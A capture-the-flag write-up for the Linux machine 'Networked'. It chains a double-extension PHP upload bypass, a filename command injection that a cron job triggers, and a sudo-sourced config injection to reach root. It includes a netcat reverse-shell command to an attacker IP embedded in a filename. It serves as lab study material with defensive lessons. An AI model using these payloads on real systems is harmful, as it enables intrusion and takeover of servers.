# Networked

> **OS:** Linux
> **Difficulty:** [unverified]
> **Status:** Rooted

## TL;DR

Double-extension PHP upload (`.php.png`) with `GIF89a;` magic bytes → www-data shell → cron-job command injection via filename → guly shell → sudo-able script with bash variable-assignment injection through sourced config → root.

## Foothold (Apache → www-data)

- Found `/backup.tar` containing the PHP source code of the upload feature.
- Uploaded `shell.php.png` (double-extension bypass) prefixed with `GIF89a;` magic bytes (MIME bypass).
- Apache happily executed the `.php.png` as PHP.
- Triggered the shell via `uploads/10_10_16_2.php.png?cmd=whoami`.

## Lateral Movement (www-data → guly)

- Found a cron job: `*/3 * * * * php /home/guly/check_attack.php`.
- The script called `exec("rm -f $path$value")` with the filename unsanitised.
- Created a filename containing a shell-injection payload:

  ```bash
  touch ';nc 10.10.16.2 5555 -e /bin/sh;.php'
  ```

- When cron ran, the resulting command was:

  ```
  rm -f /path/;nc 10.10.16.2 5555;.php
  ```

  The semicolons split it into three statements, the middle one being a reverse shell as `guly`.

## Privilege Escalation (guly → root)

- `sudo -l` showed `/usr/local/sbin/changename.sh` runnable NOPASSWD.
- The script allowed **spaces** in user input, and wrote them into a config file.
- The config file was then **sourced** by `/sbin/ifup`.
- Input `NAME: test bash` produced a line `NAME=test bash` in the config.
- When bash sources that file, `NAME=test bash` is parsed as "set `NAME=test` **and then execute `bash`** with that env var" — which spawned a root shell.

## Lessons learned

### File-upload bypasses

- Double extensions (`file.php.png`) can bypass naive validation.
- Magic bytes (`GIF89a;`) defeat MIME-type checks.
- Different functions parse the same filename differently — check how the server reads the extension vs how the OS invokes the interpreter.

### Command-injection techniques

- **Filenames are injection vectors** — `;command;.ext`.
- Semicolons split commands in bash, so a single `exec()` call becomes many.
- Audit every `exec()` / `system()` call for unsanitised input.

### Bash variable assignment

- `VAR=value` → just sets the variable.
- `VAR=value command` → sets the variable **and** executes the command.
- Sourced files execute line-by-line as bash.
- Spaces matter: `VAR=testbash` is one assignment; `VAR=test bash` is an assignment plus a command.
